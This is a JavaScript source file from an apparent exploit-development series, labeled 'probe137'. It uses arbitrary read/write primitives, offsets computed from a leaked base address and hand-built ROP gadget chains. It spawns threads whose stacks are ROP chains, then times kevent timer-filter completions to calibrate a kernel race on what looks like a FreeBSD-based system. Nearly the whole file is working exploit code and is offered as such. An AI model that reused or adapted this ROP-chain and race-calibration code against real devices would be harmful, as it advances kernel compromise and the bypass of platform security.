// probe137 — EVFILT -15 backlog calibration with six blocking-GET ticklers.
//
// probe136 (no ticklers) showed the worker nearly keeps up with the past-
// deadline producer: of 384 decoys, n1=358 had completed when the arm syscall
// returned (arm = 1037 us, 2.70 us/attach) and the remaining 26 completed
// during the first GET (355 us).  So the 2-tickler probe135 had little or no
// backlog ahead of its victims.
//
// This probe measures the same arm with SIX blocking-GET ticklers and, unlike
// probe136, records *when* each tickler consumed its last event: each tickler
// does GET(Kd, nevents=1, timeout=NULL) then gettimeofday into its own stamp.
// When every decoy is consumed the ticklers block forever, so the final stamp
// is the time of the last completion.  max(stamp) - tvB is therefore the
// drain tail with the ticklers running - the number probe135 needs.
//
// Safe: a GET only returns one-shot knotes that are already active, i.e. whose
// own expiry task has finished with the hook.
const P137_NDEC = 384;
const P137_NTICK = 6;
const P137_ID0 = 0x1000;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51; // mov edi,[rdi]; ret

  const KEVENT = S(0x1b4b0);
  const KQUEUE = S(0x1d2d0);
  const GETTIMEOFDAY = S(0x1d930);
  const THR_NEW = S(0x1d470);

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };

  const tsPast = m(16);
  write64(tsPast + 0, -1);
  write64(tsPast + 8, 0);
  const tsZero = m(16);
  write64(tsZero + 0, 0);
  write64(tsZero + 8, 0);
  const tsSleep = m(16);
  write64(tsSleep + 0, 0);
  write64(tsSleep + 8, 50000000); // 50 ms

  const chAt = (base, i, ident, filter, flags, fflags, data, udata) => {
    const p = base + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
  };

  const decCh = m(P137_NDEC * 0x20);
  for (let i = 0; i < P137_NDEC; i++) chAt(decCh, i, P137_ID0 + i, -15, 0x1 | 0x10, 0, tsPast, 0);

  const evbuf = m(P137_NDEC * 0x20);
  const tvA = m(16);
  const tvB = m(16);
  const tvC = m(16);

  // Tickler thread: blocking GET, then stamp the time of that completion.
  const threads = [];
  for (let k = 0; k < P137_NTICK; k++) {
    const st = m(0x800);
    const tl = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const tev = m(0x20);
    const stamp = m(16);
    const H = st + 0x400;
    const BODY = H + 16;
    let ci = 0;
    const e = (x) => {
      write64(H + ci * 8, x);
      ci++;
    };
    e(t.pop_rax);
    e(t.ret);
    e(t.pop_rdi);
    e(0); // patched with the Kd fd slot
    e(MOV_EDI);
    e(t.pop_rsi);
    e(0);
    e(t.pop_rdx);
    e(0);
    e(t.pop_rcx);
    e(tev);
    e(t.pop_r8);
    e(1);
    e(t.pop_r9);
    e(0); // NULL timeout: block until an event is available
    e(KEVENT);
    e(t.pop_rdi);
    e(stamp);
    e(t.pop_rsi);
    e(0);
    e(GETTIMEOFDAY);
    e(t.pop_rsp);
    e(BODY);
    const param = m(0x68);
    write64(param + 0x00, t.pop_rax);
    write64(param + 0x10, st);
    write64(param + 0x18, 0x400);
    write64(param + 0x20, tl);
    write64(param + 0x30, ct);
    write64(param + 0x38, pt);
    threads.push({ st, H, param, stamp });
  }
  const patchKdSlots = (addr) => {
    for (const th of threads) write64(th.H + 16 + 8, addr);
  };

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const kdSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kq' });

  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rdKd' });
  calls.push({ raw: [t.pop_r8, 0, t.pop_r9, 0], tag: 'zero89' });

  for (let k = 0; k < P137_NTICK; k++)
    calls.push({ address: THR_NEW, args: [threads[k].param, 0x68], tag: 'thr' + k });

  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rdKd2' });
  calls.push({ raw: [t.pop_rdi, tvA, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvA' });

  // rdi = Kd again (tvA clobbered it), then arm the burst.
  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rArm' });
  const decSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, decCh, t.pop_rdx, P137_NDEC, t.pop_rcx, 0, KEVENT, t.pop_rdi, decSlot, t.store_rax],
    tag: 'dec',
  });

  calls.push({ raw: [t.pop_rdi, tvB, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvB' });

  // Let the ticklers drain, then count what is still active (should be 0 if
  // they consumed everything; also confirms the ticklers are alive).
  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsSleep, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep50',
  });

  calls.push({ raw: [t.pop_rdi, tvC, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvC' });

  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rRest' });
  const restSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rsi, 0,
      t.pop_rdx, 0,
      t.pop_rcx, evbuf,
      t.pop_r8, P137_NDEC,
      t.pop_r9, tsZero,
      KEVENT,
      t.pop_rdi, restSlot, t.store_rax,
    ],
    tag: 'rest',
  });

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  patchKdSlots(kdSlot);

  const outputs = [
    { tag: 'tvA', addr: tvA, length: 16 },
    { tag: 'tvB', addr: tvB, length: 16 },
    { tag: 'tvC', addr: tvC, length: 16 },
  ];
  for (let k = 0; k < P137_NTICK; k++) outputs.push({ tag: 'stamp' + k, addr: threads[k].stamp, length: 16 });
  globalThis.PROBE_OUTPUTS = outputs;
  return calls;
}
